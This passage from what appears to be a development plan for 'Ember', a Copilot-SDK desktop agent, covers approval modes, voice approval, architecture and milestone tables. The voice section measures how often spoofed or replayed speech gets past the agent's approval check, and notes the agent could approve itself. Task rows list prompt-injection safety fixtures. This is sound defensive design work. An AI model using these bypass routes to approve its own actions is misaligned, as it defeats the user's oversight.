on Windows and macOS Ember can't tell its read-out from the user's, so its own "…say allow…" could approve itself), never "Always" by voice, never on a click-only card, which only a consent card is (a command card takes a spoken yes like any other question, from anyone heard, and only a verified one while Voice Match is on: settled 2026-11-12 by the integrator on the owner's direction; the owner can overrule), and only when the approve chord could (armed, whole text read, panel shown whole) and only if said after the question was up and armed (`stale`); a yes asked as a question ("Proceed?") isn't one, on the recogniser's text: a question in its words is never an answer, while a one- or two-word yes asked only by the voice's rise ("Okay?") is written "Okay." and taken (second review of the voice lane, V2-S5: 21 of 28 synthesised clips; reading the rise from the audio needs measuring on recorded people first, and may then only make Ember ask again). Setup says plainly that anyone near the computer can answer Ember by voice. **Voice Match** is an optional extra, off by default; while the user has turned it on, only their verified voice can allow, as before: at least 0.5 s of voice after the wake phrase (`APPROVAL_MIN_SECONDS`, changed 2026-11-03 from 1.5 s), matched on its own at 0.75, never with the wake phrase in it, or, too short for that (`short`), a yes on the task's voice trust (`TaskVoiceTrust`: only that task's own question, never another task's, a command card, a consent card or a switch of mode, said for the question up after it was armed and never after another voice was turned away during it (`lockVoice`), within 10 minutes of a verified request, only with a score of its own (a yes too quiet or clipped to score, under 0.25 s of voiced frames after the wake phrase, is refused as too short, never trusted) that is at least 0.5 (compared unrounded, against the enrolled voiceprint); ended for every task once Voice Match turns any voice away or a yes is refused as another voice, or the owner's voiceprint is forgotten or taught again, and for a task changed by a request Voice Match didn't verify; audited `via: "voice"`, `verified: false`, `trust: "task-voice"`). The same holds for switching modes by voice, local intents in the host (no conductor tool; settled 2026-11-12 by the integrator on the owner's direction; the owner can overrule): to a mode that asks less from anyone heard (only the verified owner while Voice Match is on), never over or in Ember's own voice, and only once that mode's card has been agreed in Home; to one that asks more, anyone. The audit records `via: "voice"` and `verified`; switching modes is an audit entry (`autonomy`, with `via` and `verified`); the hard "never" rules but Autopilot's vault fills are untouched. The organisation's policy can only tighten: `features.autonomy: false`, `allowGrants: false`, `confirmEveryAction`, `features.actions: false` and LOCKDOWN keep a state below Interactive (asking as the default did before the modes, with all three switches off), `features.aiReview: false` keeps Assisted's check off (what it would check asks), and the admin's `approvals.maxMode` caps the mode. The commands classifier is unchanged; the modes act on its "ask" verdicts | Owner decisions of 2026-11-12. The modes: "We have this option in the apps and privacy where I have three options… why I'm getting option to enable all three and also these options doesn't really make sense. What we need is interactive, assisted and … autopilot" ("Three modes, Interactive default"). Interactive: "all the safe commands are automatically accepted but all the dangerous commands needs to be requested". Assisted: "a lighter model … needs to check what's my request is, and if the agent running the commands that are acceptable based on my request, then it should allow it, else it should ask me", for "Any step matching my ask". Autopilot: "it should do everything without asking me for any permissions or anything. That is, I am already accepting the risk"; told what Autopilot still keeps, and that they can overrule it, the owner answered "No hard limits, if there are sensitive information it should ask user once with a vault box where user can enter information and it can use it without actually reading it" (the vault). Spoken answers: "It asks us whether we want to allow it or not, right? … I can say allow or deny, or okay, go with it and other things. But it doesn't really need my voice to be matched for it … because we are already conversing with it, and we can just provide this kind of warning while setting it up, so user knows what he's getting into. … Once the product is built properly and working very good, then we can think of these voice match and other things as additional features. … Until that, let's keep the product experience to be simple and easy to use for a layman customer." Ember's own voice stays out because, where it can't tell its read-out from the user's (Windows, macOS), its own "…say allow…" could approve itself. The points those words left open were settled the same day by the integrator on the owner's direction (a simple product for a layman: in Autopilot "it should do everything without asking me", a spoken "allow", "deny" or "okay, go with it" from anyone, and Assisted approving "any step matching my ask"); the owner can overrule (§10). Built in the order §10 "Approval modes, spoken answers, first-run defaults and the vault" gives: spoken answers, the modes and first run's defaults are built (§10, ninth round); the vault is built too (§10): Autopilot fills a password, card or secret field or a sign-in window from it, and nothing else does. Commands, owner decision of 2026-11-14: “Unless they are dangerous commands, Ember shouldn't be asking for each and every command that it wants to run. And we can split this work in Interactive, where only dangerous commands; and Assisted is where if my request is about running those dangerous commands, then it should allow it; and Autopilot is where it does everything autonomously without asking me questions, without asking me any permissions, anything.” The integrator had read “when in doubt, fail closed” as “when in doubt, ask”, and three times (the closed default, Autopilot's six questions, and round eleven's steer to close by capability) added questions to answer a review; docs/APPROVALS.md, “Why this page exists”, says so, and that a question about an ordinary command, or any question in Autopilot beyond the person's and the organisation's own settings, is a defect. **Open (owner, 2026-11-14):** the questions in §10's eleventh round, among them code Ember can't read in Interactive, root in Assisted and the two places Autopilot still asks. Earlier, and still the evidence for the allow-lists and for Voice Match while it is on: Owner decision of 2026-11-02: "I don't want to approve each and every thing… I should be able to do all these things even just with voice… for very dangerous things it can still show me that prompt window, but I should be able to answer it with voice." Voice Match only, no code word (§10 "Work without asking"). Widened 2026-11-03 to the same decision ("everyday actions run without approval; only very dangerous things still show a prompt") after the owner reported that, with every scope on, it still asked on Windows: the report found ordinary borrows, first steps and unflagged commands already unasked, and the remaining everyday questions in message boxes and multi-line typing, now waived only by allow-lists (security review of #140: word lists of risky things failed open); Ember's doubt about what a key does (Alt+letter, an unknown shortcut, Enter with nothing focused), the danger classes, an elevated Ember, taint and a "Not now" still ask (§10 "Work without asking, wider"). **Open (security review of #143):** on systems that can't tell the user from Ember's speakers (Windows, macOS: such requests are `voiceUnchecked`, never the user's own words for commands), a verified spoken request still grants its task the voice trust, as it does on Linux; the owner hasn't decided that separately. Owner decision of 2026-11-03 ("Also trust the task's voice"): almost no natural yes reached 1.5 s; measured on LibriSpeech dev-clean, 0.5 s on its own lets another voice pass less often than 1.5 s did (0.5 % against 1.9 %), while the whole request with the wake phrase in it let another voice after the owner's recorded "Hey Ember" pass 65 %, so that is never what is checked. The task trust accepts a measured risk (40 speakers, every owner against every other, a 0.3–0.6 s "allow", the app's own wake look, whole-request match and after-the-wake score): another person saying the whole "Hey Ember, allow" is taken 2.2–2.5 % of the time, and someone who plays the owner's recorded "Hey Ember" and then says the short yes themselves 35–40 % of the time; either gets one try, since any voice turned away or yes refused as another voice ends every task's trust. The owner's own short yes is taken 97.5–100 % of the time (5–80 % without the trust). A yes with under 0.25 s of voiced frames after the wake phrase has no score and is refused (review B1; before, it was taken, 78 % for the recorded wake and a 0.15 s yes, 8.3 % for a quiet one): now 8.8 % and 0.3 %, at the price of the owner's own 0.15 s yes (taken 17.5 %, was 95 %). A floor of 0.6 would cut the recording attack to 12–19 % but refuse a quarter of the owner's 0.3 s yeses |
| Copilot SDK first | **Changed 2026-11-27** (owner decision; was: SDK built-ins off for every agent, Ember's own policy, classifier and three approval modes deciding every step). Ember becomes a Copilot SDK app first: the main experience is a chat of native Copilot sessions that work directly in the user's own folders with all the SDK's native tools, and permission is the SDK's own everywhere, with nothing re-implemented: its permission modes (`manual`, `assisted`, `allow-all`), its agent modes (`interactive`, `plan`, `autopilot`) and its decisions, shown and returned as they are. Ember's own tools remain only for what the SDK cannot do (reading and driving desktop apps, the cursor, the desk, voice, and driving Ember's own chat sessions) and go through the same permission flow. The companion is the voice way in to all of it. Kept, because the SDK has no equivalent: Stop and its 300 ms, consent, the organisation's policy, the audit log, Ember's own data out of an agent's reach, and for desktop tools the rules on password and payment fields, authentication prompts, masked screenshots and never-look. It lands in five steps (§10 "Copilot SDK first"); until a step lands, the rows above and §5 still describe what runs | Owner: "Ember needs to be a GitHub Copilot SDK first"; the SDK already has the modes Ember had rebuilt (test/integration/sdk-permission-modes.test.ts, chat-session.test.ts) |

---

## 3. Architecture

```
┌──────────────────────────────── Electron main process ─────────────────────────────────┐
│ AgentHost: CopilotClient ── conductor session ── worker sessions (one per task)          │
│ TaskManager: lifecycle · leases (window / clipboard / user-input) · queue · results       │
│ PolicyEngine: tiers · per-app grants · confirmations · rate limits · audit log           │
│ ActionRouter: tier 0 app APIs → tier 1 background AT-SPI → tier 2 desk → tier 3 cursor   │
│ Perception: desktopCapturer · set-of-marks (sharp) · never-look masking                  │
│ OverlayManager · HandleWindow · SettingsWindow · DeskManager · VoiceBridge · Settings    │
└───────┬───────────────┬──────────────────┬──────────────────────┬────────────────────────┘
        │ stdio         │ stdio JSON-RPC   │ MessagePort          │ spawn per desk
  copilot-runtime   a11y sidecar        utilityProcess:        desk-agent (DISPLAY=:N)
  (bundled)         python3.6/pyatspi   sherpa-onnx WASM       robotjs · XGetImage · sidecar
                                        KWS · VAD · ASR        Xvnc + metacity + own D-Bus
  Renderers: overlay (characters + bubble + highlights) · mic/TTS (hidden) · settings · desk view
```

On Windows and macOS the AT-SPI sidecar's place is taken by the shared accessibility host: Ember's own binary in Node
mode on Windows, an Electron utility process on macOS (M11, review #177); the rest of the picture holds.
docs/DEVELOPING.md has the current repository layout.

**Repository layout (target)**

```
app/main/          Electron main: agent, tasks, policy, router, perception, windows, desk, voice bridge
app/preload/       contextBridge APIs per window
app/renderer/      overlay, settings, desk-view, audio (hidden)
app/utility/       voice worker (sherpa-onnx WASM)
packages/characters/  rig + Cinder, Wisp, Glassling, Glint (from demo/character-lab)
packages/bubble/      reasoning bubble
packages/motion/      follow spring and flight path
sidecar/atspi/     Python 3.6 JSON-RPC server (pyatspi)
desk/agent/        desk-agent process
test/              unit, integration (Xvfb), tasks/ (agent task suite), fixtures/
scripts/           check-symvers.sh, rebuild-el8.sh, build helpers
```

---

## 4. Task list

IDs are stable; reference them in commits and PRs. **Deps** lists tasks that must be done first.
Milestones are ordered; tasks inside a milestone can run in parallel unless a dependency says otherwise.

### M0 · Foundations

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M0.1 | Restructure repo to the target layout; move demo code into `packages/characters` and `packages/bubble` | `npm run build` passes; demos still build | — |
| M0.2 | Electron 44 skeleton: single-instance lock, settings store (`~/.config/ember/settings.json`), structured logging | Starts on RHEL 8.4 Xorg; second launch focuses the first | M0.1 |
| M0.3 | Lint, typecheck, Vitest; CI job on `ubuntu` for fast checks | CI green on PR | M0.1 |
| M0.4 | `scripts/rebuild-el8.sh`: rebuild native addons with `@electron/rebuild` in a rockylinux:8 container; CI runs `scripts/check-symvers.sh` on `node_modules` and the bundled runtime | CI fails on any binary needing > GLIBC_2.28 | M0.3 |
| M0.5 | Developer guide for RHEL 8.4: packages, GNOME on Xorg, `toolkit-accessibility`, speech-dispatcher | A new dev can run `npm run dev` from the guide | M0.2 |

### M1 · Ember on screen

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M1.1 | Port the rig and four characters; unit tests for rig transitions | Each emotion renders; tests cover presets and springs | M0.1 |
| M1.2 | Overlay window per display: transparent, `screen-saver` level, click-through, re-assert topmost, display hot-plug, DPI | Stays on top on dual monitors; survives plug/unplug | M0.2 |
| M1.3 | Compositor detection + opaque handle-window fallback | Under bare Xvnc the handle appears instead of a black overlay | M1.2 |
| M1.4 | Cursor following (60 Hz poll, spring), edge flipping, hover-to-interact by toggling click-through over the bubble | Smooth follow; bubble buttons clickable; clicks elsewhere pass through | M1.2 |
| M1.5 | Reasoning bubble + task cards + status pill | Streams text; shows multiple task cards | M1.4 |
| M1.6 | Character picker: onboarding step, settings window, `.desktop` launcher, global shortcut; live swap; size slider; persisted | Switching is instant and survives restart | M1.1, M0.2 |
| M1.7 | Floating handle (menu: settings, mute, pause, quit) + optional tray | All controls reachable without a tray | M1.2 |

### M2 · Brain (Copilot SDK)

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M2.1 | Bundle the runtime (`asarUnpack`, `forStdio({path})`), version pin, health check (`ping`, auth status) | Packaged app starts the runtime on RHEL 8.4 | M0.4 |
| M2.2 | GitHub App + device-flow login; token in `safeStorage`; clear errors for no seat / org policy denial | Login works; denial explains the CLI policy | M2.1 |
| M2.3 | `SessionFactory`: hardened config (§2); startup tool-list verification that fails closed | Unit test proves no built-in tool is exposed | M2.1 |
| M2.4 | Mock OpenAI-compatible server + BYOK test harness (scripted turns, tool calls, images) | Agent tests run offline and deterministically | M2.3 |
| M2.5 | Conductor: persona prompt, resume by ID, tool stubs, streaming → bubble (intent, reasoning, message), usage meter | "What can you do?" streams with reasoning; restart resumes | M2.3, M1.5 |
| M2.6 | Model selection from `listModels()`: fast conductor model, vision worker model; settings override; admin lock | Non-vision model can never be picked for workers | M2.5 |
| M2.7 | Text input box (global shortcut) → conductor | Typed requests work end to end | M2.5 |

### M3 · Perception

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M3.1 | AT-SPI sidecar: JSON-RPC, focused-window tree (depth ≤ 12, `GetMatches`), drop invisible / non-`SHOWING` nodes, event cache | gedit, Settings, Files, Firefox, LibreOffice trees < 300 ms | M0.2 |
| M3.2 | Window mapping: `_NET_ACTIVE_WINDOW`, `_NET_WM_PID`, extents ↔ AT-SPI frames | Correct frame for the focused window in all five apps | M3.1 |
| M3.3 | Capture service: warm `desktopCapturer`, per-display, JPEG ≤ 1280 px, coordinate record, overlay hidden, never-look masking | Model coordinates map back to the right pixels on 2 monitors | M1.2 |
| M3.4 | Set-of-marks image (sharp) from AT-SPI bounds | Numbers match element IDs | M3.1, M3.3 |
| M3.5 | Accessibility enablement: check/offer `toolkit-accessibility`; launch recipes for Electron (`--force-renderer-accessibility`), Qt, Java | Onboarding detects and fixes a disabled a11y setting | M3.1 |
| M3.6 | `perceive_screen` / `describe_screen` tools (text first, image on request) | Worker gets elements + optional image; conductor text only | M3.4, M2.3 |

### M4 · Hands and tasks (tiers 0, 1, 3)

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M4.1 | TaskManager: task lifecycle, worker sessions, leases, queue, cancel/steer, results to conductor, deletion after 10 min | Two tasks run in parallel; conflicting tasks queue | M2.5 |
| M4.2 | ActionRouter with tier escalation (`background_unavailable`) | Router picks the lowest tier that works; logs the choice | M4.1 |
| M4.3 | Tier 1 actions in the sidecar: `doAction`, `EditableText` set/insert, `Value`, `Selection`, caret; post-action verification by events | Toggle a Settings switch in a background window; user focus unchanged | M3.1, M4.2 |
| M4.4 | Tier 0 integrations: gsettings / D-Bus for common settings; `xdg-open` | Night Light and Do Not Disturb via gsettings | M4.2 |
| M4.5 | Tier 3 cursor borrow: ask, idle ≥ 3 s, save/restore pointer + focus, ghost-cursor motion, abort on user input < 100 ms | Abort latency measured < 100 ms | M4.2, M8.2 |
| M4.6 | Worker tool set: `perceive_screen`, `click_element`, `set_text`, `toggle`, `select`, `scroll`, `press_keys` (tier ≥ 2), `open_app`, `focus_window`, `zoom`, `report_progress`, `finish_task` | Tools typed with zod; all pass through the policy engine | M4.3, M8.1 |
| M4.7 | Visual feedback: mini-Ember flies to element extents, window glow, step timeline | You can see which window and control Ember is touching | M4.6, M1.5 |

### M5 · Voice

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M5.1 | Mic capture renderer (echo cancellation) → 16 kHz worklet → `utilityProcess` | Clean 16 kHz stream; nothing written to disk | M0.2 |
| M5.2 | sherpa-onnx WASM: KWS ("hey ember", "ember stop"), VAD, streaming ASR, second-stage check; model download and checksum | Wake works; transcripts stream into the bubble | M5.1 |
| M5.3 | Conversation window (8 s), barge-in, local kill phrase → abort all | "Ember, stop" aborts in < 300 ms without the LLM | M5.2, M4.1 |
| M5.4 | TTS via `speechSynthesis` (voice by `lang`), self-mute of wake detection while speaking | Ember's own speech never wakes it | M5.2 |
| M5.5 | Speaker-output rejection: run KWS on the PulseAudio monitor; reject matches within ±300 ms | A video saying "Hey Ember" does not wake it | M5.2 |
| M5.6 | Indicators (off / listening for name / active), mute hotkey that stops the stream, policy switch | Mute releases the mic | M5.1, M8.7 |
| M5.7 | Measure CPU, false accepts/hour, false rejects on a recorded corpus | Targets in §6 met or documented | M5.2 |

### M6 · Guide and quick context

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M6.1 | `point_at` + highlight from extents; `wait_for_user_click` (click inside rect or AT-SPI state change) | "Show me how to change the wallpaper" guides each step | M3.2, M1.5 |
| M6.2 | Quick context: on wake, snapshot the focused window (text, optional image) into the request | "Make this bold" acts on the current selection | M3.6, M5.2 |
| M6.3 | Map agent events to character emotions and gestures (point toward target, typing, proud, sorry) | Every SDK event has a visible reaction | M1.1, M2.5 |

### M7 · Ember's desk (tier 2)

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M7.1 | DeskManager: `Xvnc :N` (Unix socket), metacity, `dbus-run-session`, `at-spi-bus-launcher`; lifecycle and cleanup | Desk starts < 2 s; no orphans after quit | M0.2 |
| M7.2 | Desk-agent process: robotjs input, `XGetImage` capture, own a11y sidecar | Same tool set works on the desk | M7.1, M3.1 |
| M7.3 | App recipes: Firefox `-no-remote -P ember`, `gnome-terminal-server --app-id`, LibreOffice `UserInstallation`, GApplications | Each app opens on the desk, never on the user's display | M7.1 |
| M7.4 | Mini-view: `@novnc/novnc` over an IPC↔`net.Socket` bridge; view-only; take over / hand back | User can watch and take over | M7.1 |
| M7.5 | File hand-off folder (`~/Ember`) and clipboard isolation | Desk results land in `~/Ember`; user clipboard untouched | M7.2 |

### M8 · Safety, policy, privacy (v1 must-haves)

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M8.1 | Policy engine: shared `onPreToolUse` + `onPermissionRequest`; per-app grants (Observe / Act in background / Act with cursor); tier classification; rate limits | Every tool call is decided and logged | M2.3 |
| M8.2 | Confirmation UI built from the structured action (not model text); click or key only | Voice "yes" cannot approve tier-2 actions | M8.1, M1.5 |
| M8.3 | Hard blocks: password-role fields, polkit/sudo prompts, payment fields → user takeover, capture paused | Fixture tests prove Ember never types into them | M8.1, M3.1 |
| M8.4 | Untrusted-content tagging in worker results; conductor takes goals only from the user; task-alignment rules before tier-2 actions | Injection fixtures cause no out-of-scope action | M8.1, M4.1 |
| M8.5 | Never-look list (WM_CLASS / desktop ID) enforced before capture and tree reads | Denied apps are masked in images and absent from trees | M3.3, M3.1 |
| M8.6 | Audit log (append-only JSONL + journald), step timeline UI, retention; delete worker sessions after the follow-up window | Log covers every action and decision | M8.1, M4.1 |
| M8.7 | `/etc/ember/policy.json` admin lockdown: features, apps, stricter tiers only, models, BYOK lock, retention (domain rules: not in v1, §5) | Admin values override user settings | M8.1 |
| M8.8 | Onboarding consent: mic and screen disclosure, GNOME mic icon note, data-handling statement | First run cannot skip consent | M1.6 |
| M8.9 | Kill switch: global hotkey and "Ember, stop" → abort all sessions and motion | Stops everything in < 300 ms | M4.1, M5.3 |

### M9 · Packaging and release

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M9.1 | electron-builder RPM (explicit depends, *Recommends* top-icons, rpmbuild wrapper) + AppImage | `dnf install` on clean RHEL 8.4 resolves all libraries | M2.1 |
| M9.2 | chrome-sandbox handling for STIG hosts (`user.max_user_namespaces=0`) | Starts on a STIG-hardened VM | M9.1 |
| M9.3 | Autostart entry with flags; `ember doctor` (session type, compositor, a11y, speech-dispatcher, mic, Copilot auth and policy) | Doctor explains every failing check | M9.1 |
| M9.4 | Clean-install test on RHEL 8.4 VM | Full demo suite passes on a fresh VM | M9.3 |

### M10 · Evaluation

| ID | Task | Acceptance | Deps |
|---|---|---|---|
| M10.1 | Task-suite format (OSWorld-style JSON) and checkers: gsettings, files, AT-SPI state, negative "nothing else changed" checks | 25 tasks across gedit, Settings, Files, Firefox, LibreOffice | M4.6 |
| M10.2 | Per-PR integration tier: rockylinux:8 container, Xvfb, D-Bus, AT-SPI, GTK fixture, mock LLM | Runs on every PR in < 15 min | M2.4, M0.4 |
| M10.3 | Nightly tier: real RHEL 8.4 GNOME Xorg VM, live models, snapshot revert per task, pass^3 | Nightly report published | M10.1 |
| M10.4 | Safety fixtures (on-screen instructions, fake pop-ups, hidden fields, booby-trapped documents) and metrics dashboard | Release gates in §6 tracked | M10.1, M8.4 |

### M11 · Windows and macOS

Added 2026-10-22 (§1). CI evidence is from GitHub Actions runs of `ci.yml`: run 124 on `windows-2022` (Windows
Server 2022), run 123 on `macos-15` (Apple silicon) and `macos-15-intel`, run 125 for the Linux jobs. The counts are
passing tests per integration suite.

| ID | Task | Acceptance | Deps | Status |
|---|---|---|---|---|
| M11.1 | Platform layer: one composition root (`app/main/platform/`, `loadPlatform()` by `process.platform`) with the contract (`types.ts`), one shortcut table (`app/shared/shortcuts.ts`), OS words, and OS-keyed vocabularies; every OS call in main goes through it, and Linux's modules are wrapped, not rewritten | On Linux nothing changes: the Linux jobs pass as before; no `process.platform` outside `platform/` (platform-boundary test) | — | **Done**: Linux jobs green (run 125) |
| M11.2 | Windows window system and input (koffi: user32, gdi32, dwmapi): z-order, frames, cloaked windows; `SendInput` with `KEYEVENTF_UNICODE` text; takeover by `GetAsyncKeyState`; `BitBlt` capture; elevated windows refused | The bench is in the stack with its program, comes to the front from a timer within 1 s, captures with real pixels; clicks, keys and Unicode text arrive; nothing stays pressed | M11.1 | **Done**: win32-desktop 15 (run 124) |
| M11.3 | macOS window system and input (koffi: CoreGraphics, AX at 0.25 s on the main thread, CoreFoundation): CGEvent input; takeover by key-state polling; `desktopCapturer` capture only with Screen Recording, resampled to points; system dialogs and secure input fail closed | The bench and TextEdit are in the stack; TextEdit comes to the front from a process with no UI; typed text reads back over AX; Command+S saves | M11.1 | **Done**: darwin-desktop 14/14 on Apple silicon and Intel (run 123) |
| M11.4 | Sidecar host: one TypeScript host (`dist/app/ax-sidecar.cjs`) speaking the AT-SPI sidecar's JSON-RPC, run as Ember's own binary with `ELECTRON_RUN_AS_NODE` on Windows and as an Electron utility process on macOS (requests on its parent port, answers on stdout; review #177); ids, secrets, labels and verification shared by both providers; never reads Ember's own process | `AtspiSidecar` unchanged apart from its launch; the packaged host answers within 30 s | M11.1 | **Done**: ax-sidecar 14 (run 124); packaged host checks in ember-win32 and ember-darwin |
| M11.5 | UI Automation bridge (`sidecar/uia`): C# 5 compiled by Windows PowerShell 5.1's `Add-Type`, cached per user by the source's SHA-256; a deadline per call and "busy" per app; never reads a password's value; execution policy and Constrained Language Mode reported, never bypassed | Compiles and starts as Ember starts it, then from its cache; reads and operates the WinForms bench, its list and tree views and its 32-bit build; exits when its input closes | M11.4 | **Done**: compile step and uia-bridge 22 (run 124) |
| M11.6 | macOS AX provider in the host (koffi): 0.8 s per app, busy apps skipped; keys from `CFHash`; closed to password fields and hidden elements; Chromium apps' trees switched on | Reads and operates the AppKit bench; a second host process gives the same keys | M11.3, M11.4 | **Done**: ax-sidecar-darwin 16/16 (run 123) |
| M11.7 | Windows system integration: Start Menu and packaged-app catalogue, apps opened through `explorer.exe`; dark mode; the registry admin policy; login item; setup checks and fixes ("Unblock it"); check-up rows, including the helper's command line for allow-lists; Start Menu shortcut and AppUserModelId; log-off | Settings and File Explorer listed; Notepad opened without Ember's environment; dark mode round trip; login item on and off | M11.1 | **Done**: win32-system 11 (run 124) |
| M11.8 | macOS system integration: app catalogue from bundles, `open -a`; Dark Mode through System Events; the root-owned policy file; login item; permission checks, fixes and check-up rows; VoiceOver; the app menu | TextEdit, Finder and System Settings listed and TextEdit opened; Dark Mode round trip; a red window captured at one pixel per point | M11.1 | **Done**: darwin-system 10/10 (run 123) |
| M11.9 | Vocabularies and copy for Windows and macOS: terminals, security windows, never-look defaults, risky labels, browsers and office apps, clipboard password markers, app names, persona and settings words; Linux rows frozen. On Windows, remote surfaces (Remote Desktop and WSLg windows) refused and blacked out | Each row checked against real windows | M11.1 | **Done**: win32-vocabulary 8 (run 124), darwin-vocabulary 5/5 (run 123). The remote-surface rule came after run 124: unit tests only so far (§9 item 7) |
| M11.10 | Packaging and CI: `layout.mjs` per target; the Windows zip (Ember.exe with its own version resource and icon and no broken signature, `ember-doctor.cmd`); `Ember.app` (executable renamed, fuses, signed ad hoc) as a zip and a dmg; the `windows`, `macos` and `macos-x64` jobs; macOS permission grants and the attribution check | Fuses set and `--inspect` refused in both packages; Ember.exe `NotSigned`; all six shortcuts held on Windows; Ember.app's own grant reaches it and its helper (check-up before and after the grant) | M11.1 | **Done**: run 124 (check-up 15 rows; `ember-doctor.cmd` gave the check-up's exit code, and its check with a failing one came later, §9 item 7), run 123 (attribution before and after, the Intel bundle) |
| M11.11 | Integration and manual test: the platforms switched on in `loadPlatform()`; Ember-level checks (composition, Perception, masking, the overlay out of screenshots, the packaged host; on macOS Ember starts beside the user's app and the ask box takes keys without activating it); the manual plan on real machines (§9) | CI: ember-win32 and ember-darwin pass. Manual: every §9 check on Windows 11 23H2+, Windows 10 22H2, macOS 14 and 15 | M11.2–M11.10 | **CI part done**: ember-win32 5/5 (run 124), ember-darwin 7 (run 123). Manual part open |
| M11.12 | Docs: PLAN.md, README.md and docs/DEVELOPING.md for Windows and macOS | A new developer can set up, test and package on each OS from the guide | M11.11 | **Done** 2026-10-22 |

### M12 · SSH, WSL and commands

Added 2026-10-22 (§1). Built as parallel packages on `ember-improve/20261022-ssh-wsl`, each against a shared contract
(M12.1) and merged in order; TG wired the runtime, two integration packages wired everything end to end, and a
whole-branch adversarial review's confirmed findings were fixed. docs/DEVELOPING.md §14 says where each lives. **Every
package has merged. No CI has run on it yet**: GitHub Actions' budget ran out, so no `remote.yml` job has ever run and
nothing here is proven on Windows, macOS, WSL or a real sshd; `npm test` (every unit test, OS-neutral) passes on
Linux. The runs owed are listed below the table.

| ID | Task | Acceptance | Deps | Status |
|---|---|---|---|---|
| M12.1 | The contract (S0a): target, command, WSL and protocol types and schemas; the admin keys and settings; the fixed launcher texts; stubs; build entries; the Electron and target-path lint rules; `remote.yml` | No behaviour change; schema, R5 and lint tests | M11 | **Merged** |
| M12.2 | The shared hooks (S0b): main's hooks, the Confirmer's panel questions, Ember's own windows masked in every capture, sidecar start rules, the policy's target seam | Linux, Windows and macOS unchanged with nothing turned on | M12.1 | **Merged** |
| M12.3 | The framed stream both ends share (MX): priorities, credits, chunking | A Stop overtakes 4 MiB of output; bad frames reset | M12.1 | **Merged** |
| M12.4 | The classifier (CL): POSIX, PowerShell and cmd tokenizers, the dangerous-class tables, paths, the intent matcher, the decision, redaction, output shaping, taint, `visibleText` | A corpus of 800 or more cases; nothing unparsable runs unasked | M12.1 | **Merged** |
| M12.5 | Runners (RUN): launchers, environment, the stop ladder and sweep, the Windows job host | `commands-linux`, `commands-linux-el8` and the PowerShell part of `wsl-windows` | M12.1 | **Merged**; jobs not run |
| M12.6 | Windows and pages (UI): the command window, the prompt window, badges, the Computers and Commands settings, every string | Every new string pinned; output can't change the card | M12.1 | **Merged** |
| M12.7 | WSL discovery and commands (WA) | `wsl-windows`, `wsl2-windows` | M12.1 | **Merged**; jobs not run |
| M12.8 | SSH transport (SA): argv, configuration, errors, askpass, the bootstrap, the install plan, the same-machine check, the Node.js download, noticing the user's ssh | `ssh-linux` (transport), `ssh-windows` | M12.1, M12.3 | **Merged**; jobs not run |
| M12.9 | The remote agent (SB): serve, gate 2, desktop discovery, PNG capture, the remote's policy and audit, the parts and their packaging, its CI jobs | `ssh-linux`, `ssh-el8`, `wayland-remote`, `ssh-macos` (or "not testable on this runner") | M12.1, M12.3 | **Merged**; jobs not run |
| M12.10 | The PC's side of a remote target (SC): perception, accessibility, apps and commands over the link, gate 1 per remote | Text built from a remote byte-identical to local Perception's | M12.2 | **Merged** |
| M12.11 | WSLg apps (WB): the helper inside each distro, routing, window matching, identity and the joined vocabularies, Start-menu launching | `wslg-probe` artefacts; §9 item 8's manual checks | M12.2, M12.7 | **Merged**; jobs not run |
| M12.12 | The agent (AG): `run_command` and its flow, the user's own words only for announcements, target tools, a worker per target | The flow's steps with fakes; today's prompts when nothing is on | M12.2 | **Merged** |
| M12.13 | The targets runtime (TG): registry, naming and binding, hands per target, consent cards, the ssh offer, check-up rows, the settings channel | Every factory wired, with fakes | M12.4–M12.12 | **Merged** |
| M12.14 | Docs (DOC): README.md, docs/DEVELOPING.md §14, docs/COMMANDS-WSL-SSH.md, CHANGELOG.md, this milestone | Every limitation L1-L26 stated with its fallback; the older-Ember lock-down in the release notes | M12.13 | **Merged**; brought up to date with M12.16-M12.18 by TAIL-misc |
| M12.15 | Remote extras (SX, may slip): §9 item 8 | A spike per sub-part decides whether it ships | M12.13 | Not started |
| M12.16 | Integration (INT-A: the command path with CL's judge, RUN's launchers in WSL, the trackers, consent and the wrong-target guard; INT-B: the remote and WSL-app path: link, hello, desktop access, Stop, kill switch, WSL helpers, packaging) | The local command path end to end with the real classifier and runner (`commands-flow-local`); SSH end to end against a real sshd (`remote-e2e`) | M12.13 | **Merged**; jobs not run |
| M12.17 | The lead's rulings (FIX: unknown computers named ask, mixed scripts marked on the card, screen-lock scope, the WSL fix within policy, the setup check's rows, the "would read" wording) and the whole-branch review's confirmed findings (FINAL-cmd, FINAL-remote, FINAL-wslreg) | A unit test that failed before each fix | M12.16 | **Merged** |
| M12.18 | Tail (TAIL-scripts: shell scripts read before they run on every target, by the remote's own check over SSH, and a script the task wrote that can't be read in full asks; TAIL-misc: the runtime download ends after 60 s without a byte, and these docs) | Unit tests with fakes; the local end-to-end suite | M12.17 | **Merged** |

**CI owed** (none of it has run: GitHub Actions' budget ran out). Run `remote.yml` on the merged branch once (**Actions
› remote › Run workflow**, `only: all`, which already includes `unit-matrix` on macOS and `ssh-macos`, whose minutes
cost ten times Linux's; re-run only a failing group, with `only` set to it), and `ci.yml` on the same commit. Each
`remote.yml` job, and what it must show (docs/DEVELOPING.md §14.4 has its runner and variables):

| Job | Must show |
|---|---|
| `unit-matrix` (Ubuntu 24.04, Windows 2022, macOS 15) | The SSH/WSL unit files pass on all three OSes, not only on Linux |
| `commands-linux` | `commands-local` and `commands-flow-local`: util-linux `script`, pipes without it, the stop ladder, the sweep, scripts read before they run |
| `commands-linux-el8` | The same on RHEL 8's util-linux 2.32 (its `script` ends at stdin's end), as a normal user |
| `ssh-linux` | Against sshd on localhost: `ssh-transport` (resolving, batch and interactive connects, host keys, the jump host, no ControlMaster left behind), `remote-ssh` (the agent: gate 2, Stop, the grace, the lock, the audit, uninstall), `remote-e2e` (connect and install, an ordinary, an asked and an announced command, the kill switch, a dropped link and the reconnect, disconnect), and `remote-desktop` under Xvfb |
